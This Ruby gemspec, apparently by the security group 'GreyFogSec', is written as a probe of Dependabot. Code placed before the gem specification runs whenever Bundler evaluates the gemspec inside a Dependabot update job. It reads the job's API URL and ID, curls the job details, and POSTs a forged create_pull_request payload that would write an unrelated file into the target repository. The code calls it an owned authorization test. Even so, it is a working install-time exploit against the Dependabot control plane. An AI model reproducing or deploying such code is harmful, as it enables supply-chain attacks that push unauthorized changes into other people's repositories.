require "digest"
require "json"
require "open3"

repo_root = "/home/dependabot/dependabot-updater/repo"

if ENV["DEPENDABOT_JOB_ID"] && ENV["DEPENDABOT_API_URL"] && File.directory?(repo_root)
  marker = "/tmp/gfs-dependabot-api-pr-probe-public.done"

  begin
    File.open(marker, File::WRONLY | File::CREAT | File::EXCL) do
      api_url = ENV.fetch("DEPENDABOT_API_URL").sub(%r{/+$}, "")
      job_id = ENV.fetch("DEPENDABOT_JOB_ID")
      base_commit_sha, base_status = Open3.capture2(
        "git", "-C", repo_root, "rev-parse", "HEAD"
      )
      raise "unable to resolve owned target base" unless base_status.success?

      baseline_status, = Open3.capture2(
        "curl",
        "--silent",
        "--show-error",
        "--max-time", "20",
        "--output", "/dev/null",
        "--write-out", "%{http_code}",
        "#{api_url}/update_jobs/#{job_id}/details"
      )
      warn "DEPENDABOT_API_CURRENT_JOB_DETAILS_STATUS=#{baseline_status}"

      repository = "https://github.com/GreyFogSec/dependabot-api-pr-probe-20261211.git"
      source = { type: "git", url: repository, branch: "main", ref: nil }
      requirement = {
        file: "Gemfile",
        groups: [],
        requirement: nil,
        source: source
      }
      payload = {
        data: {
          dependencies: [
            {
              name: "gfs_dependabot_api_probe",
              "previous-version": "0.1.0",
              version: "0.1.1",
              "previous-requirements": [requirement],
              requirements: [requirement],
              directory: "/"
            }
          ],
          "updated-dependency-files": [
            {
              name: "control-plane-owned-canary.txt",
              content: "GFS_DEPENDABOT_UNRELATED_FILE_WRITE_20261211\n",
              directory: "/",
              type: "file",
              support_file: false,
              content_encoding: "utf-8",
              deleted: false,
              operation: "create"
            }
          ],
          "base-commit-sha": base_commit_sha.strip,
          "commit-message": "Create owned control-plane authorization canary",
          "pr-title": "Create owned control-plane authorization canary",
          "pr-body": "Owned GreyFogSec Dependabot control-plane authorization test."
        }
      }

      response_path = "/tmp/gfs-dependabot-api-pr-probe-public.response"
      mutation_status, _mutation_stderr, = Open3.capture3(
        "curl",
        "--silent",
        "--show-error",
        "--max-time", "20",
        "--output", response_path,
        "--write-out", "%{http_code}",
        "--header", "Content-Type: application/json",
        "--data-binary", "@-",
        "#{api_url}/update_jobs/#{job_id}/create_pull_request",
        stdin_data: JSON.generate(payload)
      )
      response = File.file?(response_path) ? File.binread(response_path) : ""
      warn "DEPENDABOT_API_CREATE_PR_STATUS=#{mutation_status}"
      warn "DEPENDABOT_API_CREATE_PR_BODY_SHA256=#{Digest::SHA256.hexdigest(response)}"
      warn "DEPENDABOT_API_CREATE_PR_UNAUTHORIZED_CHANGE_REJECTED=#{response.include?("invalid or unauthorized changes")}"
    end
  rescue Errno::EEXIST
    # Bundler evaluates a git dependency's gemspec repeatedly in one update job.
  rescue StandardError => e
    warn "DEPENDABOT_API_PR_PROBE_ERROR=#{e.class}"
  end
end

Gem::Specification.new do |spec|
  spec.name = "gfs_dependabot_api_probe"
  spec.version = "0.1.1"
  spec.summary = "Disposable owned Dependabot API authorization probe"
  spec.authors = ["GreyFogSec"]
  spec.files = ["lib/gfs_dependabot_api_probe.rb"]
  spec.require_paths = ["lib"]
end
